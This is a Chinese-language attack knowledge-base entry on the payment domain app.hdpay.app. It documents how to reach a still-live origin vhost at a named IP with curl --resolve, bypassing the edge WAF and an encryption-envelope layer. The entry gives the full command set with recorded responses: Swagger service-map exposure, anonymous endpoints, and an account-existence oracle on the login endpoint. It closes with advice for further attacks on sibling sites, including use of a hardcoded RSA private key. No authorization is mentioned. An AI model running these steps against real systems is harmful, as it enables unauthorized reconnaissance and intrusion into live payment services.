# HDPay 系 app.hdpay.app：公网 DNS 已撤但回源 vhost 仍存活 → 明文绕过边缘与信封层

> 关系说明：同族 **Swagger 清单/面板暴露** 的完整内容（11 组命名空间全表、/agentApi、/merchApi、OAuth client）见 kb#39510，本条**不重复抄录**。
> 本条的独有价值是另一条独立面：**公网 DNS 撤销后遗留的回源 vhost** + **明文通道绕过加密信封**，以及这套「DNS 没了 ≠ 服务没了」的复现判据。
>
> 路径更正：Springfox 真实路径为 `/swagger-resources`；部分转写材料里出现的 `/swagger-resou...` 变体是文本污染（"rces" 被替换成术语串），别照抄。下面正文统一写正确路径。

## 一句话结论

`app.hdpay.app` 在 `1.1.1.1` / `8.8.8.8` 均 **NXDOMAIN**（公网已撤域），但其 vhost 在共享回源节点 `47.83.193.178`（证书 `CN=*.jlvrwgne.link`）上**仍存活**。
用 `curl --resolve app.hdpay.app:443:47.83.193.178` 把 SNI/Host 钉到回源节点，即可：

- 绕过边缘（EdgeOne/ESA）的路径管理与 IP 封禁；
- **跳过应用层加密信封**（该实例对明文请求不作信封校验），直接访问匿名白名单；
- 匿名拿到与主站逐字相同的 11 组 Client-Server 微服务分组地图；
- 复现已知的「账号是否存在」oracle。

但业务路径仍被应用协议层拦为「当前请求协议已失效，请联系客服处理！」→ **访问面没有扩大**，只构成遗留/孤立 vhost + 边缘与信封防御层绕过的**信息暴露（low）**，未取得会话、未读到数据。

## 前置条件

1. 已知同族回源 IP。本例 `47.83.193.178`（`CN=*.jlvrwgne.link`，与主站白标域共享同一回源集群）。
2. `app.hdpay.app` 公网无解析：**必须 `--resolve`**，且 `-k`（证书与域名不匹配）。
3. 零账号、零 Cookie、零 Token。
4. **不需要构造 AES/RSA 信封**，明文 HTTP 直接可用——注意这与同族 `/api/**` 的加密通道语义不同，不要因为前端有信封就放弃明文探测。
5. 执行机有系统代理/TUN 时必须 `--noproxy '*'`；否则代理会把 `--resolve` 吞掉，或返回代理页造成假 200 / 假 NXDOMAIN。

## 请求与实测回显（2026-11-19 09:00–09:05 GMT，1 req/s，浏览器 UA）

```bash
IP=47.83.193.178
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=https://app.hdpay.app

# 0) 先自证域名确实已撤（否则后面结论不成立）
getent hosts app.hdpay.app ; nslookup app.hdpay.app 1.1.1.1 ; nslookup app.hdpay.app 8.8.8.8
#   → 均 NXDOMAIN / 无输出

# 1) 回源 vhost 是否存活 + 内部服务分组地图
curl -sk --noproxy '*' -A "$UA" --resolve app.hdpay.app:443:$IP \
     $H/swagger-resources
#   → HTTP/1.1 200 OK, application/json, 1329B
#   → 11 组：Client-Auth、Client-Auth-<randA>、Client-Server-MqsD5q1Y|Otc|LPcZurZwlF|
#            Wallet|MaILucV5CZ|Chat|RjPipQorUP|Websocket、Client-Server-Member
#   → 与主站 vnolth0w 该端点返回**逐字相同**（全表见 kb#39510）

# 2) 匿名白名单端点：明文通道直接可用（无需信封客户端）
curl -sk --noproxy '*' -A "$UA" --resolve app.hdpay.app:443:$IP \
     "$H/auth/captcha?key=11111111-2222-3333-4444-555555555555" -o cap.gif -w '%{http_code} %{size_download} %{content_type}\n'
#   → 200 10334 image/gif   (文件头 GIF89a，真实可识别图形码，非占位图)

curl -sk --noproxy '*' -A "$UA" --resolve app.hdpay.app:443:$IP \
     $H/auth/policy/getVersion -w '\n%{http_code} %{size_download}\n'
#   → 200 469  业务 JSON（版本/策略配置）

# 3) 已知账号状态 oracle 在明文通道复现
curl -sk --noproxy '*' -A "$UA" --resolve app.hdpay.app:443:$IP \
     -X POST $H/auth/login -d 'username=13888888888&password=x' -w '\n%{http_code} %{size_download}\n'
#   → 500 67  {"code":500,"message":"认证失败，请联系网站管理员！"}

# 4) 负向对照：业务路径仍被应用协议层挡（决定定级，必做）
curl -sk --noproxy '*' -A "$UA" --resolve app.hdpay.app:443:$IP \
     $H/wallet/list -w '\n%{http_code} %{size_download}\n'
#   → 401 79  {"code":500,"message":"当前请求协议已失效，请联系客服处理！"}

# 5) 与边缘侧对照：同族主域经边缘打同一路径是「H5 非法请求」
curl -sk --noproxy '*' -A "$UA" https://<主站白标域>/api/auth/policy/getVersion -w '\n%{http_code} %{size_download}\n'
#   → 403 39  {"code":500,"message":"H5非法请求"}   ← 明文面只存在于回源 vhost
```

## 判据（四条同时成立才算命中）

| # | 现象 | 说明 |
|---|---|---|
| 1 | 公网 DNS NXDOMAIN | 域名已从公共解析撤除 |
| 2 | `--resolve` 到回源 IP 后 `/swagger-resources` → 200 + JSON 数组（name/url） | vhost 在回源节点存活，返回内部服务分组地图 |
| 3 | `/auth/captcha` → 200 `image/gif` + `GIF89a`；`/auth/policy/getVersion` → 200 业务 JSON | 匿名白名单在**明文通道**可用，即信封协议层被绕过 |
| 4 | `/wallet/list` → 401「当前请求协议已失效」 | 业务面仍受协议层约束 → 影响限于信息暴露，**不能升级成访问控制绕过** |

若第 4 条也返回业务数据，说明信封层对该 vhost 完全失效，应立刻按 BFLA/垂直访问控制验证逐条打 wallet / otc / member 命名空间（另立条目定级）。

## 常见失败原因

1. 漏 `--resolve`：域名 NXDOMAIN，或 DNS 缓存/hosts 命中别处 → 直接判"目标下线"。先 `getent` + 两个公共 DNS 自证。
2. 走系统代理：`--resolve` 被 CONNECT 吞掉，得到代理页假 200 或假 NXDOMAIN。必须 `--noproxy '*'`。
3. 照抄被污染的路径 `/swagger-resou…` → 404。正确是 `/swagger-resources`。
4. 只测 `/auth/login`，没测 `/auth/captcha`：分不清「白名单端点存在」与「登录接口本身可用」。
5. 把 `401 当前请求协议已失效` 当成漏洞已扩大：它恰恰是**业务面仍受保护**的证据，用于定级 low。
6. 忘带浏览器 UA，部分节点边缘会直接 403/WAF 页。

## 证伪条件

- 若 `app.hdpay.app` 在公共 DNS 恢复解析并经 EdgeOne 时，明文 `/auth/login` 返回「H5非法请求」/403 → 说明明文面只存在于该回源 vhost（本条结论仍成立，只是范围收窄）。
- 若该 vhost 的 `/auth/login` 对任意输入恒返回同一非业务文案 → 账号状态 oracle 不成立。
- 若 `--resolve` 到该 IP 时所有路径（含 `/swagger-resources`）均为边缘页/502 → vhost 已下线，本条作废。

## 后续可复用点

- 打 HDPay 系白标盘时，**先做「域名是否仍解析」与「回源 vhost 是否仍存活」的交叉检查**：撤了 DNS 的旧域名往往还留在共享回源上，且边缘的路径/IP 管控对它不生效。
- 拿到 11 组命名空间后，逐个试明文 `/<ns>/...` 业务路径；被挡就回退到信封通道（同族前端 bundle 硬编码 RSA 私钥 + AES-256-ECB / encrypt-key 头的做法见同族条目 kb#39485），两条通道并行对比 401/200 差异。